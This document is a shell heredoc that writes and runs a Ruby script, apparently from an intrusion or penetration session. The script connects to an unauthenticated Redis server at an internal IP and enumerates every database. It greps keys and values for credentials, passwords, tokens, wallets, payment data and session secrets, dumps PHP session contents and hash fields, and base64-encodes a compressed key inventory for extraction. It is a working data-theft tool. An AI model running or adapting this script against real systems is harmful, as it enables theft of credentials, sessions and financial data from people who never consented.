cat > /tmp/rdump.rb <<'RBEOF'
require "socket"
require "zlib"
require "base64"
require "timeout"

HOST = "10.235.174.131"; PORT = 6379

class Redis
  def initialize(host, port)
    @s = TCPSocket.new(host, port)
  end
  def cmd(*args)
    out = +"*#{args.size}\r\n"
    args.each do |a|
      a = a.to_s
      out << "$#{a.bytesize}\r\n" << a << "\r\n"
    end
    @s.write(out)
    read_reply
  end
  def read_reply
    line = @s.gets
    return nil if line.nil?
    t = line[0]; rest = line[1..-1].to_s.chomp
    case t
    when "+" then rest
    when "-" then raise "ERR #{rest}"
    when ":" then rest.to_i
    when "$"
      n = rest.to_i
      return nil if n < 0
      data = @s.read(n)
      @s.read(2)
      data
    when "*"
      n = rest.to_i
      return nil if n < 0
      arr = []
      n.times { arr << read_reply }
      arr
    else
      raise "bad reply #{line.inspect}"
    end
  end
end

r = Redis.new(HOST, PORT)
puts "PING=#{r.cmd('PING')}"
puts "DBSIZE0=#{r.cmd('DBSIZE')}"
puts r.cmd('INFO','keyspace').to_s
dbinfo = []
(0..15).each do |db|
  begin
    r.cmd('SELECT', db)
    n = r.cmd('DBSIZE')
    dbinfo << "db#{db}=#{n}"
  rescue => e
    dbinfo << "db#{db}=ERR"
  end
end
puts "DBSIZES " + dbinfo.join(" ")

r.cmd('SELECT', 0)
keys = []
cursor = "0"
loop do
  res = r.cmd('SCAN', cursor, 'COUNT', 1000)
  cursor = res[0].to_s
  keys.concat(res[1] || [])
  break if cursor == "0"
end
sess = keys.select { |k| k.start_with?("PHPREDIS_SESSION:") }
other = keys - sess
puts "SCANDB0 total=#{keys.size} sessions=#{sess.size} other=#{other.size}"

hist = Hash.new(0)
other.each do |k|
  p = k.to_s.split(":").first.to_s
  p = k.to_s[0,48] if p.empty?
  hist[p] += 1
end
puts "== PREFIX HISTOGRAM (top 100) =="
hist.sort_by { |k,v| -v }.first(100).each { |k,v| puts "#{v}\t#{k}" }

KW = /cpay|credencial|xrob|transfer|payment|pago|wallet|token|session|auth|login|company|admin|secret|passw|oauth|sso|employee|empleado/i
tsv = []
hits = []
ctx = []
other.each do |k|
  t = r.cmd('TYPE', k).to_s
  ttl = r.cmd('TTL', k).to_i
  if t == 'string'
    v = r.cmd('GET', k)
    v = v.to_s
    tsv << "#{k}\tstring\tttl=#{ttl}\tlen=#{v.bytesize}"
    if k.to_s =~ KW
      hits << "KV\tttl=#{ttl}\tlen=#{v.bytesize}\t#{k}\t#{v[0,1500].inspect}"
    end
    if v =~ /cpay|credencial|xrob/i
      ctx << "CTX\t#{k}\t#{v[0,800].inspect}"
    end
  else
    tsv << "#{k}\t#{t}\tttl=#{ttl}"
    if k.to_s =~ KW
      hits << "KEY#{t}\tttl=#{ttl}\t#{k}"
    end
  end
end

puts "== INTERESTING KEY VALUES (#{hits.size}) =="
hits.first(400).each { |h| puts h }
puts "== VALUE CTX MATCH cpay/credencial/xrob (#{ctx.size}) =="
ctx.first(200).each { |h| puts h }

# scan PHPREDIS_SESSION values for cpay/credencial/xrob
puts "== SESSION VALUE SCAN =="
sh = []
sess.each do |k|
  v = r.cmd('GET', k)
  next if v.nil?
  if v =~ /cpay|credencial|xrob/i
    sh << "SESS\t#{k}\t#{v[0,400].inspect}"
  end
end
puts "sessions_with_keywords=#{sh.size}"
sh.first(100).each { |h| puts h }

tsv << "==SESSIONS=#{sess.size}"
z = Zlib::Deflate.deflate(tsv.join("\n"))
b64 = Base64.strict_encode64(z)
puts "== ALLKEYS_B64 len=#{b64.size} =="
puts b64[0, 380000]

# DB1
puts "== DB1 =="
r.cmd('SELECT', 1)
puts "db1 dbsize=#{r.cmd('DBSIZE')}"
k1 = []
c = "0"
loop do
  res = r.cmd('SCAN', c, 'COUNT', 1000)
  c = res[0].to_s
  k1.concat(res[1] || [])
  break if c == "0"
end
puts "db1 keys=#{k1.size}"
k1.each do |k|
  t = r.cmd('TYPE', k).to_s
  ttl = r.cmd('TTL', k).to_i
  if t == 'string'
    v = r.cmd('GET', k).to_s
    puts "DB1KEY ttl=#{ttl} len=#{v.bytesize} #{k}"
    puts "DB1VAL #{k} :: #{v[0,4000].inspect}"
  else
    puts "DB1KEY type=#{t} ttl=#{ttl} #{k}"
    if t == 'hash'
      hk = r.cmd('HKEYS', k)
      puts "DB1HASH keys=#{hk.size} #{hk.first(100).inspect}"
      (hk||[]).first(100).each do |f|
        fv = r.cmd('HGET', k, f)
        puts "  DB1H #{f}=#{fv.to_s[0,500].inspect}"
      end
    end
  end
end
puts "DONE"

RBEOF
cd /tmp && timeout 120 ruby /tmp/rdump.rb 2>&1 | head -c 250000
